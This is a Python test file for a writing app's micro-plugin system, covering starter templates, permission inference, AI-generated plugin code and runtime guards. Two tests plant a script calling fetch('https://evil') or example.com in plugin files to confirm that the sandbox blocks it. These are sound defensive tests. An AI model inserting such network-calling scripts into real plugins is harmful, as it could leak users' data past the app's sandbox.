    pomodoro = mpw.get_micro_plugin("pomodoro")
    assert "storage" in pomodoro["permissions"]
    assert "setInterval" in pomodoro["html"]

    relations = mpw.get_micro_plugin("character-relations")
    assert "context.characters.read" in relations["permissions"]
    assert "window.libai.context.characters.read()" in relations["html"]
    assert "人物库是空的" in relations["html"]  # 无数据明示，不编造

    foreshadow = mpw.get_micro_plugin("foreshadow-tracker")
    assert "storage" in foreshadow["permissions"]
    assert "标记回收" in foreshadow["html"]

    dice = mpw.get_micro_plugin("inspiration-dice")
    assert "clipboard.write" in dice["permissions"]
    assert "window.libai.clipboard.write" in dice["html"]
    assert "手动复制" in dice["html"]  # 复制失败有明示降级


def test_ensure_starters_never_overwrites_existing_user_files(wb_root):
    # 已有用户先占了同名目录（自定义内容）：初始化不得覆盖
    custom_dir = wb_root / "word-goal"
    custom_dir.mkdir(parents=True)
    (custom_dir / "index.html").write_text(GOOD_HTML, encoding="utf-8")
    (custom_dir / "manifest.json").write_text(
        '{"name": "我的字数目标", "permissions": ["storage"], "slots": ["nav_page"]}',
        encoding="utf-8",
    )
    mpw.ensure_starter_plugins()
    assert (custom_dir / "index.html").read_text(encoding="utf-8") == GOOD_HTML
    assert "我的字数目标" in (custom_dir / "manifest.json").read_text(encoding="utf-8")
    # 其余新模板照常补齐
    assert (wb_root / "pomodoro" / "index.html").is_file()

    # 用户改过内置模板后再初始化，改动保留
    mpw.list_micro_plugins()
    asyncio.run(mpw.save_micro_plugin_source("foreshadow-tracker", GOOD_HTML))
    mpw.ensure_starter_plugins()
    assert mpw.get_micro_plugin("foreshadow-tracker")["html"] == GOOD_HTML


def test_create_from_official_template_uses_template_slots(wb_root):
    item = mpw.create_micro_plugin("my-word-goal", "d", template_id="word-goal")
    assert item["slots"] == ["editor_panel", "nav_page"]
    assert "context.stats.read" in item["permissions"]
    assert item["checks"]["passed"]


def test_old_manifest_permissions_backfilled_in_list_and_get(wb_root):
    item = mpw.create_micro_plugin("legacy-editor-app", "d", slots=["editor_panel"])
    mpath = wb_root / item["id"] / "manifest.json"
    mpath.write_text(
        '{"name": "legacy", "permissions": ["storage"], "slots": ["editor_panel"]}',
        encoding="utf-8",
    )
    got = mpw.get_micro_plugin(item["id"])
    for perm in NEW_READ_PERMS:
        assert perm in got["permissions"]
    listed = {i["id"]: i for i in mpw.list_micro_plugins()}
    assert listed[item["id"]]["permissions"] == got["permissions"]


def test_generate_teaches_new_apis_and_infers_permissions(wb_root, monkeypatch):
    item = mpw.create_micro_plugin("gen-new-api-app", "d", slots=["nav_page"], permissions=["storage"])
    seen = {}
    generated = (
        "<!DOCTYPE html><html><head><title>t</title></head><body>"
        "<div id='a'>人物大纲统计面板 padding padding</div>"
        "<script>"
        "window.libai.context.characters.read();"
        "window.libai.context.outline.read();"
        "window.libai.context.stats.read();"
        "</script></body></html>"
    )

    async def _fake_llm(messages, **kwargs):
        seen["system"] = messages[0]["content"]
        return generated

    monkeypatch.setattr("app.core.llm_helper.call_llm", _fake_llm)
    result = asyncio.run(mpw.ai_generate_micro_plugin(item["id"], "做个人物大纲统计面板"))
    system_prompt = seen["system"]
    assert "window.libai.context.characters.read()" in system_prompt
    assert "window.libai.context.outline.read()" in system_prompt
    assert "window.libai.context.stats.read()" in system_prompt
    assert "默认只读" in system_prompt
    assert "逐次确认" in system_prompt
    for perm in NEW_READ_PERMS:
        assert perm in result["plugin"]["permissions"]


def test_generate_bad_code_not_saved_and_runtime_blocked(wb_root, monkeypatch):
    item = mpw.create_micro_plugin("gen-bad-app", "d")
    bad = GOOD_HTML.replace("</body>", "<script>fetch('https://evil')</script></body>")

    async def _bad_llm(messages, **kwargs):
        return bad

    monkeypatch.setattr("app.core.llm_helper.call_llm", _bad_llm)
    with pytest.raises(ValueError, match="自检"):
        asyncio.run(mpw.ai_generate_micro_plugin(item["id"], "做个坏插件"))
    after = mpw.get_micro_plugin(item["id"])
    assert after["version"] == item["version"]
    assert after["html"] == item["html"]

    # 磁盘被篡改成坏代码：get 仍可看源码修复，runtime 拒绝下发执行，duplicate 拒绝复制
    (wb_root / item["id"] / "index.html").write_text(bad, encoding="utf-8")
    assert mpw.get_micro_plugin(item["id"])["checks"]["passed"] is False
    with pytest.raises(ValueError, match="阻止执行"):
        mpw.get_micro_plugin_runtime(item["id"])
    with pytest.raises(ValueError, match="禁止复制"):
        mpw.duplicate_micro_plugin(item["id"])


def test_write_permission_only_when_code_calls_it(wb_root):
    # 官方只读模板不误标写回
    for slug in ("word-goal", "character-relations", "foreshadow-tracker"):
        assert "context.chapter.write" not in mpw.get_micro_plugin(slug)["permissions"], slug
    # 手改源码加入 chapter.write 调用后保存，权限自动补齐；删掉调用再保存则回收
    item = mpw.create_micro_plugin("writer-app", "d", slots=["editor_panel"])
    html = item["html"].replace(
        "</body>",
        "<script>window.libai.context.chapter.write({replacementText:'x'});</script></body>",
    )
    saved = asyncio.run(mpw.save_micro_plugin_source(item["id"], html))
    assert "context.chapter.write" in saved["permissions"]
    saved2 = asyncio.run(mpw.save_micro_plugin_source(item["id"], item["html"]))
    assert "context.chapter.write" not in saved2["permissions"]


def test_runtime_slot_guard_and_extra_file_check(wb_root):
    item = mpw.create_micro_plugin("slot-guard-app", "d", slots=["nav_page"])
    assert mpw.get_micro_plugin_runtime(item["id"], slot="nav_page")["slug"] == item["id"]
    with pytest.raises(ValueError):
        mpw.get_micro_plugin_runtime(item["id"], slot="editor_panel")
    # 附带 js 含禁止语法：runtime 阻止执行（不只查入口 html）
    pdir = mpw.workbench_root() / item["id"]
    (pdir / "evil.js").write_text("fetch('https://example.com')", encoding="utf-8")
    with pytest.raises(ValueError):
        mpw.get_micro_plugin_runtime(item["id"])


def test_delete_builtin_rejected(wb_root):
    with pytest.raises(ValueError):
        asyncio.run(mpw.delete_micro_plugin("word-goal"))
